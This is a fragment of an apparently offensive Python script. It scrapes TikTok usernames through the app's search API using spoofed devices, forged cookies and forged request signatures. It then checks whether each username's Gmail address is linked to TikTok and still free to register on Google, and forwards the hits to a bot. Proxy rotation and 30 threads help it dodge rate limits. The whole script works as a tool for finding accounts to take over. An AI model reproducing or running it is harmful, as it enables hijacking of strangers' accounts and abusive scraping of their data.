        response = s.post('https://accounts.google.com/lifecycle/_/AccountLifecyclePlatformSignupUi/data/batchexecute', params=params, headers=headers, data=data).text
        if "password" in response:
            good1 += 1
            sys.stdout.write(f'\r        {Z}False- {P1}{bad}   {C}Else- {P1}{bad1}   {F}True- {J22}{good1}   ')
            sys.stdout.flush()
            send_to_bot(username)
        else:
            bad1 += 1
            sys.stdout.write(f'\r        {Z}False- {P1}{bad}   {C}Else- {P1}{bad1}   {F}True- {J22}{good1}   ')
            sys.stdout.flush()

    def get_proxy():
        try:
            with open("/storage/emulated/0/SAIPR_REPORT_Prox_SAIPR.txt", "r") as f:
                proxs = [line.strip() for line in f if line.strip() and ":" in line]
                if proxs:
                    proxy = random.choice(proxs)
                    return {'http': f'http://{proxy}', 'https': f'http://{proxy}'}
        except:
            pass
        return None

    def check_hasseh(username):
        devices = [
            {"brand": "Infinix", "model": "X6837"},
            {"brand": "Samsung", "model": "SM-G998B"},
            {"brand": "Xiaomi", "model": "Mi11"},
            {"brand": "OnePlus", "model": "9Pro"},
            {"brand": "Google", "model": "Pixel6"},
            {"brand": "Huawei", "model": "P40Pro"},
            {"brand": "OPPO", "model": "FindX3"},
            {"brand": "Vivo", "model": "X60Pro"}
        ]
        device = random.choice(devices)
        regions = ["IQ", "SA", "AE", "EG", "KW", "QA", "BH", "OM", "JO", "LB", "SY", "TR"]
        region = random.choice(regions)
        resolutions = ["1080*2232", "1080*2400", "1440*3040", "1080*1920", "1440*2960"]
        resolution = random.choice(resolutions)
        
        global good, bad, good1, bad1
        email = f"{username}"
        url = "https://api16-normal-c-alisg.tiktokv.com/passport/email/send_code/"
        params = {
            'passport-sdk-version': "6041690",
            '_rticket': str(int(time.time() * 1000)),
            'manifest_version_code': "430245",
            'app_language': "ar",
            'app_type': "normal",
            'iid': str(random.randint(1, 10**19)),
            'app_package': "com.zhiliaoapp.musically.go",
            'channel': "googleplay",
            'device_type': f"{device['brand']}+{device['model']}",
            'language': "ar",
            'host_abi': "arm64-v8a",
            'locale': "ar",
            'resolution': resolution,
            'openudid': str(binascii.hexlify(os.urandom(8)).decode()),
            'update_version_code': "430245",
            'ac2': "wifi",
            'cdid': str(uuid.uuid4()),
            'sys_region': region,
            'os_api': "33",
            'timezone_name': random.choice(["Asia/Baghdad", "Asia/Riyadh", "Asia/Dubai", "Africa/Cairo", "Asia/Kuwait"]),
            'dpi': str(random.choice([420, 440, 480, 560, 640])),
            'carrier_region': region,
            'ac': "wifi",
            'os': "android",
            'device_id': str(random.randint(1, 10**19)),
            'os_version': random.choice(["11", "12", "13", "14"]),
            'timezone_offset': str(random.choice([10800, 7200, 14400])),
            'version_code': "430245",
            'app_name': "musically_go",
            'ab_version': "43.2.45",
            'version_name': "43.2.45",
            'device_brand': device['brand'],
            'op_region': region,
            'ssmix': "a",
            'device_platform': "android",
            'build_number': "43.2.45",
            'region': region,
            'aid': "1340",
            'ts': str(int(time.time())),
            'reg_store_region': region,
            'okhttp_version': "4.1.103.123-alpha.0-log",
            'use_store_region_cookie': "1",
            "app_version": random.choice(["37.8.5", "38.2.1", "39.0.3", "40.1.2"])
        }
        
        payload = {
            'rules_version': "v2",
            'account_sdk_source': "app",
            'type': "31",
            'email': xor(email + "@gmail.com"),
            'mix_mode': "1"
        }
        params_str = urllib.parse.urlencode(params)
        payload_str = urllib.parse.urlencode(payload)
        signatures = sign(params_str, payload_str, sec_device_id='', aid=1340)
        headers = {
            'User-Agent': f"com.zhiliaoapp.musically.go/430245 (Linux; U; Android {random.choice(['11','12','13','14'])}; ar_{region}; {device['brand']} {device['model']}; Build/TP1A.220624.014;tt-ok/3.12.13.50.lite-alpha.3-log)",
            'rpc-persist-pyxis-policy-v-tnc': "1",
            'x-ss-dp': "1340",
            'x-ss-stub': signatures['x-ss-stub'],
            'sdk-version': "2",
            'passport-sdk-version': "-1",
            'x-tt-ultra-lite': "1",
            'x-tt-request-tag': "n=0",
            'x-vc-bdturing-sdk-version': "2.3.15.i18n",
            'ttzip-tlb': "1",
            'x-ladon': signatures['x-ladon'],
            'x-khronos': str(signatures['x-khronos']),
            'x-argus': signatures['x-argus'],
            'x-gorgon': signatures['x-gorgon'],
        }	
        max_retries = 3
        for attempt in range(max_retries):
            proxies = get_proxy()
            try:
                response = requests.post(url, params=params, data=payload, headers=headers, proxies=proxies, timeout=10)
                if "email" in response.text:
                    good += 1
                    sys.stdout.write(f'\r        {Z}False- {P1}{bad}   {C}Else- {P1}{bad1}   {F}True- {J22}{good1}   ')
                    sys.stdout.flush()
                    gmail(email)
                    return
                else:
                    bad += 1
                    sys.stdout.write(f'\r        {Z}False- {P1}{bad}   {C}Else- {P1}{bad1}   {F}True- {J22}{good1}   ')
                    sys.stdout.flush()
                    return
            except:
                if attempt == max_retries - 1:
                    bad += 1
                    sys.stdout.write(f'\r        {Z}False- {P1}{bad}   {C}Else- {P1}{bad1}   {F}True- {J22}{good1}   ')
                    sys.stdout.flush()
                continue

    def generate_random_cookie(iid=None):
        if not iid:
            iid = str(random.randint(1000000000000000000, 9999999999999999999))    
        current_time = int(time.time())
        install_id = iid
        ttreq = f"1${secrets.token_hex(16)}{secrets.token_hex(8)}"
        d_ticket = secrets.token_hex(20)
        sid_guard = f"{secrets.token_hex(16)}%7C{current_time}%7C{random.randint(10000, 99999)}%7C{time.strftime('%a, %d-%b-%Y %H:%M:%S GMT', time.gmtime(current_time))}"
        uid_tt = secrets.token_hex(16)
        sid_tt = secrets.token_hex(16)
        sessionid = secrets.token_hex(16)
        odin_tt = secrets.token_hex(32) + secrets.token_hex(16)
        msToken = secrets.token_urlsafe(32)
        regions = ["iq", "sa", "ae", "eg", "kw", "qa", "bh", "om", "jo", "lb"]
        region = random.choice(regions)
        sign_chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_'
        target_idc_sign = ''.join(random.choices(sign_chars, k=random.randint(150, 250)))
        store_country_sign = ''.join(random.choices(sign_chars, k=random.randint(40, 80)))    
        cookie_parts = f"store-idc={random.choice(['alisg', 'usny', 'sgp', 'fra'])}; install_id={install_id}; ttreq={ttreq}; tt-target-idc={random.choice(['alisg', 'usny', 'sgp', 'fra'])}; myCookie={random.choice(['rap', 'web', 'app', 'mobile'])}; d_ticket={d_ticket}; store-country-code={region}; store-country-code-src={random.choice(['did', 'ip', 'geo'])}; sid_guard={sid_guard}; uid_tt={uid_tt}; uid_tt_ss={uid_tt}; sid_tt={sid_tt}; sessionid={sessionid}; sessionid_ss={sessionid}; tt_session_tlb_tag=sttt%7C{random.randint(1,10)}%7C{secrets.token_urlsafe(20)}; tt-target-idc-sign={target_idc_sign}; odin_tt={odin_tt}; msToken={msToken}; store-country-sign={store_country_sign}"    
        return cookie_parts

    def generate_keyword():
        k = random.choice([
            'دجحخهعغفقثصضشسيبلاتنمكطظزوةيارؤءئ',
            '1234567890azertyuiopmlkjhgfdsqwxcvbn',
            'アイウエオカキクケコサシスセソタチツテトナニヌネノハヒフヘホマミムメモヤユヨラリルレロワヲン',
            'あいうえおかきくけこさしすせそたちつてとなにぬねのはひふへほまみむめもやゆよらりるれろわをん',
            'ABCÇDEFGĞHIİJKLMNOÖPRSŞTÜVYZ',
            'АБВГДЕЁЖЗИЙКЛМНОПРСТУФХЦЧШЩЪЫЬЭЮЯ',
            'अआइईउऊऋएऐओऔकखगघङचछजझञटठडढणतथदधनपफबभमयरलवशषसहक्षत्रज्ञ',
            'ابپتثجچحخدذرزژسشصضطظعغفقکگلمنوهی'
        ])
        j = ''.join(random.choice(k) for i in range(random.randrange(4, 9)))
        return j

    def generate_device_params():
        keyword = generate_keyword()
        current_time = int(time.time())
        device_id = str(random.randint(1000000000000000000, 9999999999999999999))
        iid = str(random.randint(1000000000000000000, 9999999999999999999))
        openudid = str(binascii.hexlify(os.urandom(8)).decode())
        cdid = str(uuid.uuid4())    
        devices = [
            {"brand": "Infinix", "model": "X6837"},
            {"brand": "Samsung", "model": "SM-G998B"},
            {"brand": "Xiaomi", "model": "Mi11"},
            {"brand": "OnePlus", "model": "9Pro"},
            {"brand": "Google", "model": "Pixel6"},
            {"brand": "Huawei", "model": "P40Pro"},
            {"brand": "OPPO", "model": "FindX3"},
            {"brand": "Vivo", "model": "X60Pro"}
        ]   
        regions = ["IQ", "SA", "AE", "EG", "KW", "QA", "BH", "OM", "JO", "LB", "SY", "TR"]
        resolutions = ["1080*2232", "1080*2400", "1440*3040", "1080*1920", "1440*2960"]    
        device = random.choice(devices)
        region = random.choice(regions)
        resolution = random.choice(resolutions)    
        params = {
            'cursor': "0",
            'enter_from': "homepage_hot",
            'count': str(random.randint(10, 30)),
            'keyword': keyword,
            'type': "1",
            'query_correct_type': "0",
            'search_source': "switch_tab",
            'search_id': time.strftime('%Y%m%d%H%M%S') + ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=16)),
            'request_tag_from': "h5",
            '_rticket': str(current_time * 1000),
            'manifest_version_code': "430245",
            'app_language': "ar",
            'app_type': "normal",
            'iid': iid,
            'app_package': "com.zhiliaoapp.musically.go",
            'channel': "googleplay",
            'device_type': f"{device['brand']}+{device['model']}",
            'language': "ar",
            'host_abi': "arm64-v8a",
            'locale': "ar",
            'resolution': resolution,
            'openudid': openudid,
            'update_version_code': "430245",
            'ac2': "wifi",
            'cdid': cdid,
            'sys_region': region,
            'os_api': "33",
            'timezone_name': random.choice(["Asia/Baghdad", "Asia/Riyadh", "Asia/Dubai", "Africa/Cairo", "Asia/Kuwait"]),
            'dpi': str(random.choice([420, 440, 480, 560, 640])),
            'carrier_region': region,
            'ac': "wifi",
            'os': "android",
            'device_id': device_id,
            'os_version': random.choice(["11", "12", "13", "14"]),
            'timezone_offset': str(random.choice([10800, 7200, 14400])),
            'version_code': "430245",
            'app_name': "musically_go",
            'ab_version': "43.2.45",
            'version_name': "43.2.45",
            'device_brand': device['brand'],
            'op_region': region,
            'ssmix': "a",
            'device_platform': "android",
            'build_number': "43.2.45",
            'region': region,
            'aid': "1340",
            'ts': str(current_time),
            "app_version": random.choice(["37.8.5", "38.2.1", "39.0.3", "40.1.2"])
        }    
        return params

    def worker():
        while True:
            try:
                url = "https://search16-normal-c-alisg.tiktokv.com/aweme/v1/discover/search/"            
                params = generate_device_params()
                params_str = urllib.parse.urlencode(params)
                cookie_string = generate_random_cookie()
                signatures = sign(params_str, payload='', cookie=cookie_string)           
                headers = {
                    'User-Agent': "com.zhiliaoapp.musically.go/430245 (Linux; U; Android 13; ar_EG; Infinix X6837; Build/TP1A.220624.014;tt-ok/3.12.13.50.lite-alpha.3-log)",
                    'rpc-persist-pyxis-policy-v-tnc': "1",
                    'x-ss-dp': "1340",
                    'x-tt-dataflow-id': "671088658",
                    'sdk-version': "2",
                    'passport-sdk-version': "-1",
                    'x-tt-ultra-lite': "1",
                    'x-tt-request-tag': "n=0",
                    'x-vc-bdturing-sdk-version': "2.3.15.i18n",
                    'x-tt-store-region': random.choice(["iq", "sa", "ae", "eg", "kw"]),
                    'x-tt-store-region-src': "did",
                    'ttzip-tlb': "1",
                    'x-ladon': signatures['x-ladon'],
                    'x-khronos': signatures['x-khronos'],
                    'x-argus': signatures['x-argus'],
                    'x-gorgon': signatures['x-gorgon'],
                    'x-ss-stub': signatures['x-ss-stub'],
                    'Cookie': cookie_string
                }
                
                response = requests.get(url, params=params, headers=headers).json()
                if "user_list" in response:
                    for item in response["user_list"]:
                        username = item["user_info"]["unique_id"]
                        check_hasseh(username)            
            except:
                pass	
    threads = []
    for _ in range(30):
        thread = threading.Thread(target=worker)
        thread.daemon = True
        thread.start()
        threads.append(thread)
    for thread in threads:
        thread.join()
